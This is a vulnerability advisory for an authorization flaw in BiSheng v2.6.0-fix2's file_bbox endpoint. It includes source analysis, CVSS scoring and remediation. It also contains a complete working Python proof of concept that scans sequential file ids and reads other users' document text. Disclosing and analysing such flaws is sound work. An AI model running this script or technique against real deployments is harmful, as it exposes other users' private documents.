# BiSheng v2.6.0-fix2 knowledge file_bbox IDOR (CWE-862, CVSS 6.5)

## Summary

BiSheng v2.6.0-fix2 exposes GET /api/v1/knowledge/file_bbox without any object-level authorization: the endpoint requires a login but never checks whether the caller may read the requested file. Any authenticated low-privilege user can supply an arbitrary file_id and receive the stored bbox JSON of another user's knowledge-base or knowledge-space file, which contains page-layout coordinates and the text of each layout block. The file_id is an auto-increment integer, so ids can be enumerated; no LLM and no embedding model are needed to read an existing bbox, and the only preconditions are a valid account plus a victim file whose document parsing already produced a bbox object.

## Details

Affected product: BiSheng (dataelement/bisheng)
Affected version: v2.6.0-fix2 (verified; earlier 2.x versions were not dynamically tested)
Component: GET /api/v1/knowledge/file_bbox (knowledge service and its bbox storage path)
CWE: CWE-862 (primary), CWE-639

ROOT CAUSE

The endpoint requires a logged-in user but performs no object-level authorization:

    src/backend/bisheng/knowledge/api/endpoints/knowledge.py:634-641
    @router.get("/file_bbox")
    def get_file_bbox(
        request: Request,
        login_user: UserPayload = Depends(UserPayload.get_login_user),
        file_id: int = Query(description="File UniqueID"),
    ):
        res = KnowledgeService.get_file_bbox(request, login_user, file_id)
        return resp_200(data=res)

The service method receives login_user and never reads it. It loads the file by the caller-supplied id and returns whatever bbox object the row points to:

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:2106-2117
    @classmethod
    def get_file_bbox(cls, request: Request, login_user: UserPayload, file_id: int) -> Any:
        file_info = KnowledgeFileDao.select_list([file_id])
        file_info = file_info[0]
        if not file_info.bbox_object_name:
            return None

        minio_client = get_minio_storage_sync()

        # download bbox file
        resp = minio_client.get_object_sync(bucket_name=minio_client.bucket, object_name=file_info.bbox_object_name)
        return json.loads(resp.decode("utf-8"))

The lookup has no owner, knowledge-base, or space check. The only row scoping is the platform's implicit ORM tenant filter (tenant_filter.py:150-193 injects tenant_id = <current> into every ORM SELECT; KnowledgeFileBase declares tenant_id at knowledge_file.py:119 and the module is listed in _TENANT_AWARE_MODEL_MODULES, tenant_filter.py:77), which does not distinguish users inside the same tenant:

    src/backend/bisheng/knowledge/domain/models/knowledge_file.py:473-480
    @classmethod
    def select_list(cls, file_ids: list[int]):
        if not file_ids:
            return []
        with get_sync_db_session() as session:
            knowledge_files = session.exec(select(KnowledgeFile).where(KnowledgeFile.id.in_(file_ids))).all()
        if not knowledge_files:
            raise ValueError("Doc.IDDoes not exist")
        return knowledge_files

The id is an auto-increment integer primary key, so it is enumerable:

    src/backend/bisheng/knowledge/domain/models/knowledge_file.py:180-181
    class KnowledgeFile(KnowledgeFileBase, table=True):
        id: int | None = Field(default=None, primary_key=True)

The bbox object name is derived directly from the numeric id:

    src/backend/bisheng/knowledge/domain/services/knowledge_utils.py:170-173
    @classmethod
    def get_knowledge_bbox_file_object_name(cls, file_id: int | str) -> str:
        """Get the corresponding knowledge base filebboxFiles inminioStorage Path for"""
        return f"partitions/{file_id}.json"

The object is written during document parsing and contains the serialized TextBbox records, including their text field:

    src/backend/bisheng/knowledge/rag/pipeline/transformer/extra_file.py:51-61
        # upload bbox
        if self.knowledge_file and self.loader.bbox_list:
            file_bbox = {}
            for text_bbox in self.loader.bbox_list:
                bbox_key = "-".join([str(int(one)) for one in text_bbox.bbox])
                file_bbox[f"{text_bbox.page}-{bbox_key}"] = text_bbox.model_dump()
            file_bbox_object_name = KnowledgeUtils.get_knowledge_bbox_file_object_name(self.document_id)
            minio_client.put_object_sync(object_name=file_bbox_object_name,
                                         file=json.dumps(file_bbox, ensure_ascii=False).encode("utf-8"),
                                         content_type="application/json")
            self.knowledge_file.bbox_object_name = file_bbox_object_name

    src/backend/bisheng/knowledge/rag/pipeline/types.py:28-33
    class TextBbox(BaseModel):
        text: str = ""
        type: str = Field(default="text", description="text type")
        part_id: str = ""
        bbox: List[float] = Field(default_factory=list)
        page: int = 1

The missing check is visible by contrast with the sibling endpoint. The same router exposes /file_share, which does call the permission service:

    src/backend/bisheng/knowledge/api/endpoints/knowledge.py:624-631
    @router.get("/file_share")
    async def get_file_share_url(
        request: Request,
        login_user: UserPayload = Depends(UserPayload.get_login_user),
        file_id: int = Query(description="File UniqueID"),
    ):
        original_url, preview_url = await KnowledgeService.aget_file_share_with_auth(login_user, file_id, request=request)
        return resp_200(data={"original_url": original_url, "preview_url": preview_url})

    src/backend/bisheng/knowledge/domain/services/knowledge_service.py:2045-2065
        file = await KnowledgeFileDao.query_by_id(file_id)
        if not file:
            raise NotFoundError(msg="file not found")
        knowledge_info = await KnowledgeDao.aquery_by_id(file.knowledge_id)
        if not knowledge_info:
            raise NotFoundError(msg="knowledge not found")
        if knowledge_info.type == KnowledgeTypeEnum.SPACE.value:
            # Delegate to the knowledge space permission model.
            from bisheng.knowledge.domain.services.knowledge_space_service import (
                KnowledgeSpaceService,
            )

            space_service = KnowledgeSpaceService(request=request, login_user=login_user)
            result = await space_service.get_file_preview(file_id)
            return result["original_url"], result["preview_url"]
        await cls.permission_service.ensure_knowledge_read_async(
            login_user=login_user,
            owner_user_id=knowledge_info.user_id,
            knowledge_id=knowledge_info.id,
        )
        return await run_in_threadpool(cls.get_file_share_url, file=file)

WHY THIS IS A VULNERABILITY

We tested and rejected the following alternative explanations:

- "The file id is only known to users who can preview the file." The id is an auto-increment integer primary key (knowledge_file.py:180-181) and the bbox object name is derived from it (knowledge_utils.py:173). In the 2026-11-22 runs the victim files were 78 and 79 (consecutive ids, 79 = 78 + 1) in one run and 84 and 85 in an independent rerun; a caller can scan a numeric range. The API accepts any integer and does not receive the id from a signed or per-user token.
- "An authenticated user can read any file anyway." The permission-checked sibling /file_share returned business status 403 "No permission to operate" to the same low-privilege caller for the same file, while /file_bbox returned business status 200 with the victim content. Both routes declare the same login dependency, so the difference is the missing object-level check in the bbox path, not a global permissive policy.
- "The bbox is only layout metadata, not document content." Each bbox entry is a TextBbox whose text field is the text of that layout block (types.py:29; written by extra_file.py:56). Concatenating the blocks reconstructs the document text. In the dynamic runs the response data contained the per-run victim text marker exactly, and an independent rerun overwrote the MinIO object and observed the next HTTP response change, proving a live read from storage rather than cached or static data.
- "A middleware, dependency, or global filter performs the check." The route declares only UserPayload.get_login_user (knowledge.py:637); the service reads neither request nor login_user; and an internal caller passes None for both (citation_resolve_service.py:160). The data path is select_list([file_id]) then a MinIO read, with no call to PermissionService or KnowledgeSpaceService.
- "Knowledge spaces are a different permission model, so no check applies." /file_share explicitly delegates SPACE files to KnowledgeSpaceService.get_file_preview (knowledge_service.py:2051-2059). /file_bbox has no SPACE branch and applies no space membership or view_file check, so space files are exposed by the same omission.
- "A nonexistent id just errors, so there is no enumeration signal." The error handling itself is an oracle. A nonexistent id raises ValueError("Doc.IDDoes not exist") (knowledge_file.py:479) and is returned as business status 500; an existing file without a bbox returns business status 200 with data null; an existing file with a bbox returns business status 200 with a non-empty object. The three states let a caller distinguish existence and parse state for any id.

## Proof of Concept

Preconditions:
  - A network-reachable BiSheng v2.6.0-fix2 deployment; the shipped compose publishes the backend on 7860 (docker/docker-compose.yml:86) and the frontend on 3001 (:161).
  - A valid low-privilege account. The endpoint is not anonymous: it returns HTTP 401 without credentials, so a real login is required. The /api/v1/user/regist endpoint itself has no authentication guard, and the shipped configuration enables registration (initdb_config.yaml:72) behind a captcha (:57); create the test account through the normal registration flow first.
  - A victim file that already has a bbox object. Such a file belongs to another account (or another knowledge space) and was created by uploading and parsing a document with layout (the knowledge pipeline writes partitions/<file_id>.json for files whose parser produced bbox records). Reading an existing bbox needs no LLM and no embedding model; creating and processing the victim knowledge base in the first place requires a configured embedding model.
  - The victim file_id need not be known in advance: ids are auto-increment integers, and the script scans a bounded range.
  - Tested on v2.6.0-fix2 (commit 09b9b4d8). The test deployment had captcha enabled and RSA login encryption disabled; if your deployment enables RSA password encryption, supply the password in the encrypted form the login page sends, or reuse a browser session. The script performs no writes.

Setup:
    export BISHENG_BASE=http://127.0.0.1:7860
    export BISHENG_USERNAME='<low-privilege account>'
    export BISHENG_PASSWORD='<account password>'
    # optional, if the deployment requires a captcha for login:
    export BISHENG_CAPTCHA_KEY='<captcha key>'
    export BISHENG_CAPTCHA='<captcha answer>'
    # optional scan range (default 1..50):
    export BISHENG_START_ID=1
    export BISHENG_END_ID=100

    Windows PowerShell equivalents:
      $env:BISHENG_BASE="http://127.0.0.1:7860"
      $env:BISHENG_USERNAME="<low-privilege account>"
      $env:BISHENG_PASSWORD="<account password>"

Save the following as poc_bisheng_file_bbox_idor.py, then run:
    python3 poc_bisheng_file_bbox_idor.py

Script:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 knowledge file_bbox IDOR (CWE-862, CVSS 6.5)
# Dynamically verified 2026-11-22 against BiSheng v2.6.0-fix2.

import http.cookiejar
import json
import os
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
USER = os.environ.get("BISHENG_USERNAME", "")
PASSWORD = os.environ.get("BISHENG_PASSWORD", "")
CAPTCHA_KEY = os.environ.get("BISHENG_CAPTCHA_KEY", "")
CAPTCHA = os.environ.get("BISHENG_CAPTCHA", "")
START = int(os.environ.get("BISHENG_START_ID", "1"))
END = int(os.environ.get("BISHENG_END_ID", "50"))
MARKER = "BISHENG_MARKER_FILE_BBOX_IDOR"

JAR = http.cookiejar.CookieJar()
OPENER = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(JAR))


def call(method, path, body=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with OPENER.open(req, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def envelope(raw):
    try:
        parsed = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return None, None, None
    return parsed.get("status_code"), parsed.get("status_message"), parsed.get("data")


def main():
    if not USER or not PASSWORD:
        print("Set BISHENG_USERNAME and BISHENG_PASSWORD (a low-privilege account).")
        return 2

    login = {"user_name": USER, "password": PASSWORD}
    if CAPTCHA_KEY and CAPTCHA:
        login["captcha_key"] = CAPTCHA_KEY
        login["captcha"] = CAPTCHA
    status, raw = call("POST", "/api/v1/user/login", login)
    code, msg, _ = envelope(raw)
    print("[*] login: HTTP %s status_code %s %s" % (status, code, msg or ""))
    if code != 200:
        print("    login failed; set BISHENG_CAPTCHA_KEY/BISHENG_CAPTCHA if the")
        print("    deployment requires a captcha, or use a browser session.")
        return 3

    status, raw = call("GET", "/api/v1/user/info")
    code, msg, data = envelope(raw)
    me = data.get("user_id") if isinstance(data, dict) else None
    print("[*] identity: HTTP %s status_code %s user_id %s" % (status, code, me))
    print("[*] local run marker: %s" % MARKER)

    hits = []
    for file_id in range(START, END + 1):
        path = "/api/v1/knowledge/file_bbox?file_id=%d" % file_id
        status, raw = call("GET", path)
        code, msg, data = envelope(raw)
        if code == 500:
            state = "absent"
        elif code == 200 and data is None:
            state = "present-without-bbox"
        elif code == 200 and isinstance(data, dict) and data:
            blocks = len(data)
            sample = ""
            first = next(iter(data.values()), None)
            if isinstance(first, dict) and isinstance(first.get("text"), str):
                sample = first["text"][:60]
            state = "present-with-bbox blocks=%d sample=%r" % (blocks, sample)
            hits.append(file_id)
        else:
            state = "other"
        print("[*] file_id=%d: HTTP %s status_code %s %s" % (file_id, status, code, state))

    if hits:
        target = hits[0]
        status, raw = call("GET", "/api/v1/knowledge/file_share?file_id=%d" % target)
        code, msg, _ = envelope(raw)
        print("[*] control /file_share file_id=%d: HTTP %s status_code %s %s"
              % (target, status, code, msg or ""))
        print("    A business 403 here, next to a 200 from /file_bbox above,")
        print("    shows the same caller is denied by the permission-checked")
        print("    sibling endpoint for the same file.")
    else:
        print("[*] no bbox-bearing file ids in the scanned range; widen the")
        print("    range or use a file id known to have a bbox object.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Expected result:
  - The caller is authenticated: POST /api/v1/user/login returns HTTP 200 and business status_code 200, and /api/v1/user/info returns the account user_id. Of the two 2026-11-22 runs, the independent rerun used user 59 with a server-issued login token, while the first run authenticated the registered low-privilege account 57 with a probe-minted token; the first run is not presented as password-login evidence.
  - For victim ids the script prints "present-with-bbox" with a non-empty data object and a short text sample from the victim's document, even though the caller owns no knowledge base and no file. In the first run this was file 78 and then file 79 (= 78 + 1), both owned by user 1 (victim knowledge base 65); the independent rerun used attacker user_id 59 and victim files 84 and 85 (= 84 + 1) in knowledge base 67.
  - The same caller receives business status 403 "No permission to operate" from /api/v1/knowledge/file_share for the same file id (HTTP 200 envelope), while /file_bbox returned business 200 with the content. In the rerun the owner received business 200 from /file_share for the same file, as a positive control.
  - The oracle is visible in the scan output: file_id 999999999 returns business status 500 "Doc.IDDoes not exist"; an existing file without a bbox returns business 200 with data null; an existing file with a bbox returns business 200 with a non-empty object.
  - An anonymous GET /api/v1/knowledge/file_bbox returns HTTP 401, so a valid account is a genuine precondition.
  - The script only issues GET requests after login and changes no data. The login itself writes a normal audit-log row and session; to restore a pristine test database, remove the test account and its audit rows through the operator's normal process. No victim bbox object is modified.

## Impact

Vulnerability class: missing object-level authorization (CWE-862) with authorization bypass through a user-controlled key (CWE-639) on a knowledge-file bbox reader.

Who is affected: BiSheng v2.6.0-fix2 deployments that host multiple users, knowledge bases, or knowledge spaces. The endpoint requires authentication, so the attacker needs any valid account; the /api/v1/user/regist endpoint has no authentication guard and the shipped configuration enables registration (initdb_config.yaml:72, :57), and the default compose publishes the backend on 7860 (docker/docker-compose.yml:86), so an external user who can register or any existing low-privilege user can reach the endpoint.

Attacker capabilities:
  - Enumerate auto-increment file ids and read the bbox JSON of other users' knowledge-base and knowledge-space files.
  - Recover document content from the text of the layout blocks, not just coordinates; concatenating blocks reconstructs the parsed text.
  - Use the business-level 500 / 200-null / 200-data states as an existence and parse-state oracle for arbitrary file ids (the HTTP status is 200 in all three cases).
  - Read data without writing, deleting, or disrupting the victim's files.

CVSS 3.1: 6.5 (Medium) - CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N
  AV:N  the endpoint is an HTTP API reachable over the network; the shipped compose publishes the backend on 7860 (docker-compose.yml:86)
  AC:L  ids are sequential integers and need no special condition or race
  PR:L  a valid low-privilege account is required; anonymous requests get 401
  UI:N  no victim interaction is required
  S:U   the vulnerable service and the data are in the same application security scope; the verified impact is cross-user within one tenant
  C:H   the response carries the document's block text, which reconstructs the parsed document content
  I:N   the endpoint is read-only
  A:N   the endpoint does not affect availability

Alternative scoring:
  - If only layout coordinates are considered and the text field is treated as non-sensitive, C:L gives CVSS 3.1 4.3 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N); the live runs returned block text, so C:H is the primary.
  - If a tenant boundary is treated as a separate security scope, S:C gives CVSS 3.1 7.7 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N); cross-tenant access was not dynamically verified, so S:U is the primary.
  - If the target file id is treated as a secret (for example, a deployment with non-sequential ids), AC:H gives CVSS 3.1 5.3 (CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:N/A:N); default auto-increment ids make AC:L the primary.

## Affected products

| Field | Value |
|------|------|
| **Vendor** | `dataelement` |
| **Product** | `BiSheng` (`dataelement/bisheng`) |
| **Affected versions** | `2.6.0-fix2` (verified; commit `09b9b4d8`, GitHub Release 2026-08-11). Earlier 2.x versions were not dynamically tested. |
| **Patched versions** | None identified within the tested 2.6.x scope; v3.0.x was not tested; later 3.x releases were not tested either. |

The current default-branch `SECURITY.md` (September 2026) lists 3.0.x as the current release line and states that 2.6.x receives critical fixes only. The v2.6.0-fix2 tag itself ships a November 2024 `SECURITY.md` (14 business days, a 90-day window, and an "All other versions" unsupported table); the current default-branch policy is the one displayed on the project's private report form and is the policy this report is filed under.

The 2.6.x line receives critical fixes only; this report is provided for the maintainers' assessment and does not assert a backport obligation.

## Severity

| Field | Value |
|------|------|
| **Severity** | `Medium` |
| **Vector string** | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| **Score** | `6.5` |

Computed with the official FIRST CVSS v3.1 formula: ISS = 1-(1-0.56)(1-0.00)(1-0.00) = 0.560000; Impact (S:U) = 6.42 x 0.560000 = 3.595200; Exploitability = 8.22 x 0.85 x 0.77 x 0.62 x 0.85 = 2.835255; Base = roundup(3.595200 + 2.835255) = 6.5.

## Remediation

1. Add object-level authorization to get_file_bbox, mirroring aget_file_share_with_auth: load the file, resolve its knowledge_id and owner, then call ensure_knowledge_read_async; for SPACE files delegate to the knowledge-space permission model instead of applying the knowledge-base ACL blindly.
2. Never authorize from the caller-supplied file_id alone; always resolve the resource and check the caller against its owner/ACL.
3. Return 404 NotFound for unknown ids instead of a 500 ValueError, so the endpoint does not disclose file existence or parse state.
4. Record bbox reads in the audit log with the caller, file id, and knowledge id.
5. Until a fix ships, restrict /api/v1/knowledge/file_bbox at the gateway or disable it for untrusted users.

## Weaknesses

| # | CWE | Name | Rationale |
|:--:|------|------|-----------|
| 1 (primary) | CWE-862 | Missing Authorization | Primary weakness: the root cause described in Details. |
| 2 | CWE-639 | Authorization Bypass Through User-Controlled Key | Secondary classification supported by the same chain. |

## Timeline

| Date | Event |
|------|-------|
| 2026-11-22 | Dynamically verified against v2.6.0-fix2 |
| 2026-11-27 | Reported privately to the vendor (GitHub Security Advisory GHSA-7p8c-5cv2-pxw5) |
| 2026-12-12 | This advisory prepared for publication (vendor's 10-business-day response window expired 2026-12-11 with no response) |
| TODO | Reported to the vendor (public GitHub issue [#NNN](<issue URL>)) |

## Credit

Discovered and documented by Yongbo Yu ([ybyu-ieu](https://github.com/ybyu-ieu)).
